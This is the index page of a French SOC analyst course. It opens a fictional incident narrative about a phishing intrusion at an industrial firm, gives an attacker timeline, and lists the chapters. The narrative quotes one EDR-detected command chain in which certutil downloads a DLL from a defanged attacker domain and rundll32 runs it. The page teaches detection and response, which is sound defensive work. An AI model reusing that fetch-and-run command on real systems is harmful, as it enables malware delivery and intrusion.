---
title: Analyste SOC
source: Cyber/06 Détection & réponse/Détection & SOC/Analyste SOC.md
format: cours
revue: '2026-12-29'
---

*Détecter • Investiguer • Répondre • Construire*

**Cours complet — 54 chapitres • 9 parties • 7 annexes**

*Journaux • SIEM • Règles de détection • Investigation • Threat hunting • Réponse • Exercices*

---

## Fil rouge : Opération FALCONWATCH

> **Contexte narratif — cet incident fictif traverse tout le cours, par épisodes, et se conclut au chapitre 37.**
>
> **Karim Belkacem** est analyste SOC chez **CyberShield**, un prestataire français qui surveille 120 clients, entreprises de taille intermédiaire et grands groupes, 24 heures sur 24, avec 40 analystes. Il travaille ce matin-là quand une alerte critique remonte chez un client majeur : **Norexia**, groupe industriel spécialisé en chimie fine, 3 200 collaborateurs, quatre sites en France et en Belgique, dont deux classés d'importance vitale.
>
> **L'alerte :** lundi 9 mars 2026, 07 h 42 UTC. L'EDR CrowdStrike Falcon détecte sur le poste WKS-PROD-112, celui de l'ingénieur de production Marc Dubois, la séquence suivante : `WINWORD.EXE → cmd.exe → certutil.exe -urlcache -split -f hxxps://update-norexia[.]xyz/lib.dll C:\Users\Public\lib.dll → rundll32.exe C:\Users\Public\lib.dll,DllMain`. La détection est classée « Critical ». Un document Word n'a aucune raison de lancer une invite de commandes, qui télécharge une bibliothèque, qui est ensuite exécutée.
>
> Ce qui semble être une alerte de phishing classique va se révéler être la suite d'une intrusion commencée deux jours plus tôt. Couche après couche, l'enquête de Karim va découvrir un phishing ciblé, envoyé depuis le compte compromis d'un sous-traitant de maintenance dont les identifiants avaient été volés par un infostealer trois semaines plus tôt, puis revendus ; un outil d'accès à distance fait sur mesure, qui appelle son serveur toutes les 45 secondes ; un mouvement latéral par PsExec vers le poste d'un administrateur, WKS-IT-045 ; un Kerberoasting visant huit comptes de service, dont `svc-scada`, qui donne accès à la supervision industrielle ; 12 Go de formulations chimiques envoyés à l'extérieur avec `rclone` ; et enfin les préparatifs d'un rançongiciel, clichés instantanés déjà supprimés sur trois machines, mais chiffrement pas encore lancé.
>
> L'alerte critique arrive 47 h 30 après l'entrée de l'attaquant, et quelques heures avant le chiffrement. Chaque heure compte.
>
> L'équipe mobilisée : Karim mène l'enquête ; **Leïla Farah** fait le premier tri et cherche l'étendue ; **Antoine Roche**, ingénieur en détection, écrira les règles après l'incident ; **Sofia Leclerc**, de l'équipe CTI, renseigne sur la menace.

La chronologie complète, telle qu'elle sera connue à la fin de l'enquête, permet de situer chaque épisode. Toutes les heures sont en UTC.

| Quand (UTC) | Ce que fait l'attaquant |
|---|---|
| Trois semaines avant | Achète le mot de passe d'un sous-traitant, volé par un infostealer |
| Samedi 7 mars, 08 h 12 | Document piégé ouvert sur WKS-PROD-112 |
| Samedi, 22 h 30 | PsExec vers un poste d'administrateur |
| Dimanche, 06 h 15 | Kerberoasting : huit comptes de service |
| Dimanche, 06 h 40 | 12 Go de recherche envoyés dehors |
| Lundi, avant l'aube | Clichés supprimés, chiffrement prêt |
| **Lundi 9 mars, 07 h 42** | **L'alerte critique arrive** |

---

## Sommaire

- [Partie I — Fondations](01-partie-i-fondations/index.md)
    - [Chapitre 1 — Le SOC : mission, organisation et modèles](01-partie-i-fondations/01-chapitre-1-le-soc-mission-organisation-et-modeles.md)
    - [Chapitre 2 — Logging et télémétrie](01-partie-i-fondations/02-chapitre-2-logging-et-telemetrie.md)
    - [Chapitre 3 — Le SIEM : pipeline, langages et requêtes](01-partie-i-fondations/03-chapitre-3-le-siem-pipeline-langages-et-requetes.md)
    - [Chapitre 4 — L'écosystème d'outils au-delà du SIEM](01-partie-i-fondations/04-chapitre-4-l-ecosysteme-d-outils-au-dela-du-siem.md)
- [Partie II — Détection : l'art de voir les menaces](02-partie-ii-detection-l-art-de-voir-les-menaces/index.md)
    - [Chapitre 5 — Principes de la détection](02-partie-ii-detection-l-art-de-voir-les-menaces/01-chapitre-5-principes-de-la-detection.md)
    - [Chapitre 6 — MITRE ATT&CK pour le SOC](02-partie-ii-detection-l-art-de-voir-les-menaces/02-chapitre-6-mitre-att-ck-pour-le-soc.md)
    - [Chapitre 7 — Detection Engineering : écrire des règles de qualité](02-partie-ii-detection-l-art-de-voir-les-menaces/03-chapitre-7-detection-engineering-ecrire-des-regles.md)
    - [Chapitre 8 — YARA, Suricata et détection complémentaire](02-partie-ii-detection-l-art-de-voir-les-menaces/04-chapitre-8-yara-suricata-et-detection-complementai.md)
    - [Chapitre 9 — Détection cloud, SaaS et identités](02-partie-ii-detection-l-art-de-voir-les-menaces/05-chapitre-9-detection-cloud-saas-et-identites.md)
- [Partie III — Investigation : méthodes par domaine](03-partie-iii-investigation-methodes-par-domaine/index.md)
    - [Chapitre 10 — Principes de l'investigation SOC](03-partie-iii-investigation-methodes-par-domaine/01-chapitre-10-principes-de-l-investigation-soc.md)
    - [Chapitre 11 — Référentiels vulnérabilités utiles au SOC](03-partie-iii-investigation-methodes-par-domaine/02-chapitre-11-referentiels-vulnerabilites-utiles-au.md)
    - [Chapitre 12 - Qualification, catégorisation et évaluation de gravité](03-partie-iii-investigation-methodes-par-domaine/03-chapitre-12-qualification-categorisation-et-evalua.md)
    - [Chapitre 13 — Investigation endpoint](03-partie-iii-investigation-methodes-par-domaine/04-chapitre-13-investigation-endpoint.md)
    - [Chapitre 14— Investigation identité et Active Directory](03-partie-iii-investigation-methodes-par-domaine/05-chapitre-14-investigation-identite-et-active-direc.md)
    - [Chapitre 15 — Investigation réseau](03-partie-iii-investigation-methodes-par-domaine/06-chapitre-15-investigation-reseau.md)
    - [Chapitre 16 — Investigation cloud et SaaS](03-partie-iii-investigation-methodes-par-domaine/07-chapitre-16-investigation-cloud-et-saas.md)
    - [Chapitre 17 — Construction de timeline multi-sources](03-partie-iii-investigation-methodes-par-domaine/08-chapitre-17-construction-de-timeline-multi-sources.md)
    - [Chapitre 18 — Pièges, faux positifs et erreurs d'investigation](03-partie-iii-investigation-methodes-par-domaine/09-chapitre-18-pieges-faux-positifs-et-erreurs-d-inve.md)
- [Partie IV — Use cases : scénarios de menace](04-partie-iv-use-cases-scenarios-de-menace/index.md)
    - [Chapitre 19 — Phishing et compromission de credentials](04-partie-iv-use-cases-scenarios-de-menace/01-chapitre-19-phishing-et-compromission-de-credentia.md)
    - [Chapitre 20 — Mouvement latéral et escalade de privilèges](04-partie-iv-use-cases-scenarios-de-menace/02-chapitre-20-mouvement-lateral-et-escalade-de-privi.md)
    - [Chapitre 21 — Exécution et persistence malveillante](04-partie-iv-use-cases-scenarios-de-menace/03-chapitre-21-execution-et-persistence-malveillante.md)
    - [Chapitre 22 — Exfiltration et communication C2](04-partie-iv-use-cases-scenarios-de-menace/04-chapitre-22-exfiltration-et-communication-c2.md)
    - [Chapitre 23 — Ransomware : détection pré-déploiement et réponse](04-partie-iv-use-cases-scenarios-de-menace/05-chapitre-23-ransomware-detection-pre-deploiement-e.md)
- [Partie V — Réponse opérationnelle](05-partie-v-reponse-operationnelle/index.md)
    - [Chapitre 24 — Playbooks et procédures de réponse](05-partie-v-reponse-operationnelle/01-chapitre-24-playbooks-et-procedures-de-reponse.md)
    - [Chapitre 25 — Confinement : actions de premier niveau](05-partie-v-reponse-operationnelle/02-chapitre-25-confinement-actions-de-premier-niveau.md)
    - [Chapitre 26 — Communication, escalade et rédaction du ticket SOC](05-partie-v-reponse-operationnelle/03-chapitre-26-communication-escalade-et-redaction-du.md)
    - [Chapitre 27 — Collecte d'artefacts et préservation de preuves](05-partie-v-reponse-operationnelle/04-chapitre-27-collecte-d-artefacts-et-preservation-d.md)
    - [Chapitre 28 — Post-incident : REX, tuning et amélioration](05-partie-v-reponse-operationnelle/05-chapitre-28-post-incident-rex-tuning-et-ameliorati.md)
    - [Chapitre 29 — Gestion d'un flux d'alertes : priorisation et endurance](05-partie-v-reponse-operationnelle/06-chapitre-29-gestion-d-un-flux-d-alertes-priorisati.md)
- [Partie VI — Threat hunting](06-partie-vi-threat-hunting/index.md)
    - [Chapitre 30 — Fondamentaux du Threat Hunting](06-partie-vi-threat-hunting/01-chapitre-30-fondamentaux-du-threat-hunting.md)
    - [Chapitre 31 — Techniques de hunting concrètes](06-partie-vi-threat-hunting/02-chapitre-31-techniques-de-hunting-concretes.md)
    - [Chapitre 32 — Purple teaming et validation de détection](06-partie-vi-threat-hunting/03-chapitre-32-purple-teaming-et-validation-de-detect.md)
- [Partie VII — SOC avancé et maturité](07-partie-vii-soc-avance-et-maturite/index.md)
    - [Chapitre 33 — Automatisation SOC et SOAR](07-partie-vii-soc-avance-et-maturite/01-chapitre-33-automatisation-soc-et-soar.md)
    - [Chapitre 34 — Vulnerability Operations](07-partie-vii-soc-avance-et-maturite/02-chapitre-34-vulnerability-operations.md)
    - [Chapitre 35 — Métriques SOC, reporting et maturité](07-partie-vii-soc-avance-et-maturite/03-chapitre-35-metriques-soc-reporting-et-maturite.md)
    - [Chapitre 36 — Le SOC en 2026 : tendances et évolutions](07-partie-vii-soc-avance-et-maturite/04-chapitre-36-le-soc-en-2026-tendances-et-evolutions.md)
- [Partie VIII — Études de cas et synthèse](08-partie-viii-etudes-de-cas-et-synthese/index.md)
    - [Chapitre 37 — Cas complet : intrusion par phishing avec mouvement latéral et pré-ransomware (synthèse FALCONWATCH)](08-partie-viii-etudes-de-cas-et-synthese/01-chapitre-37-cas-complet-intrusion-par-phishing-ave.md)
    - [Chapitre 38 — Cas complet : compromission de compte M365 avec BEC](08-partie-viii-etudes-de-cas-et-synthese/02-chapitre-38-cas-complet-compromission-de-compte-m3.md)
    - [Chapitre 39 — Cas complet : threat hunt sur les LOLBins](08-partie-viii-etudes-de-cas-et-synthese/03-chapitre-39-cas-complet-threat-hunt-sur-les-lolbin.md)
    - [Chapitre 40 — Cas complet : 8 heures d'un analyste SOC — la réalité du shift](08-partie-viii-etudes-de-cas-et-synthese/04-chapitre-40-cas-complet-8-heures-d-un-analyste-soc.md)
- [Partie IX — Pratiquer : du premier journal à la première règle](09-partie-ix-pratiquer-du-premier-journal-a-la-premie/index.md)
    - [Chapitre 41 — Monter son SOC d'entraînement](09-partie-ix-pratiquer-du-premier-journal-a-la-premie/01-chapitre-41-monter-son-soc-d-entrainement.md)
    - [Chapitre 42 — Ses premières requêtes, pas à pas](09-partie-ix-pratiquer-du-premier-journal-a-la-premie/02-chapitre-42-ses-premieres-requetes-pas-a-pas.md)
    - [Chapitre 43 — Lire un journal brut, ligne par ligne](09-partie-ix-pratiquer-du-premier-journal-a-la-premie/03-chapitre-43-lire-un-journal-brut-ligne-par-ligne.md)
    - [Chapitre 44 — L'enquête en dix minutes : quoi chercher, et où](09-partie-ix-pratiquer-du-premier-journal-a-la-premie/04-chapitre-44-l-enquete-en-dix-minutes-quoi-chercher.md)
    - [Chapitre 45 — Fiches d'analyse : dix situations moins courantes](09-partie-ix-pratiquer-du-premier-journal-a-la-premie/05-chapitre-45-fiches-d-analyse-dix-situations-moins.md)
    - [Chapitre 46 — Linux dans le SOC](09-partie-ix-pratiquer-du-premier-journal-a-la-premie/06-chapitre-46-linux-dans-le-soc.md)
    - [Chapitre 47 — Alertes web et WAF](09-partie-ix-pratiquer-du-premier-journal-a-la-premie/07-chapitre-47-alertes-web-et-waf.md)
    - [Chapitre 48 — Écrire sa première règle, de A à Z](09-partie-ix-pratiquer-du-premier-journal-a-la-premie/08-chapitre-48-ecrire-sa-premiere-regle-de-a-a-z.md)
    - [Chapitre 49 — Santé des sources et tableaux de bord](09-partie-ix-pratiquer-du-premier-journal-a-la-premie/09-chapitre-49-sante-des-sources-et-tableaux-de-bord.md)
    - [Chapitre 50 — Prendre et passer un quart](09-partie-ix-pratiquer-du-premier-journal-a-la-premie/10-chapitre-50-prendre-et-passer-un-quart.md)
    - [Chapitre 51 — Exercice guidé n° 1 : le serveur de fichiers](09-partie-ix-pratiquer-du-premier-journal-a-la-premie/11-chapitre-51-exercice-guide-n-1-le-serveur-de-fichi.md)
    - [Chapitre 52 — Exercice guidé n° 2 : le site web](09-partie-ix-pratiquer-du-premier-journal-a-la-premie/12-chapitre-52-exercice-guide-n-2-le-site-web.md)
    - [Chapitre 53 — Exercice guidé n° 3 : la boîte de la comptabilité](09-partie-ix-pratiquer-du-premier-journal-a-la-premie/13-chapitre-53-exercice-guide-n-3-la-boite-de-la-comp.md)
    - [Chapitre 54 — Progresser en 90 jours](09-partie-ix-pratiquer-du-premier-journal-a-la-premie/14-chapitre-54-progresser-en-90-jours.md)
- [Annexes](10-annexes/index.md)
    - [Annexe A — Glossaire SOC](10-annexes/01-annexe-a-glossaire-soc.md)
    - [Annexe B — Event IDs Windows : référence rapide](10-annexes/02-annexe-b-event-ids-windows-reference-rapide.md)
    - [Annexe C — Cheat sheets requêtes SIEM](10-annexes/03-annexe-c-cheat-sheets-requetes-siem.md)
    - [Annexe D — Règles Sigma de référence](10-annexes/04-annexe-d-regles-sigma-de-reference.md)
    - [Annexe E — Templates SOC](10-annexes/05-annexe-e-templates-soc.md)
    - [Annexe F — Playbooks de référence](10-annexes/06-annexe-f-playbooks-de-reference.md)
    - [Annexe G — Ressources et formation](10-annexes/07-annexe-g-ressources-et-formation.md)
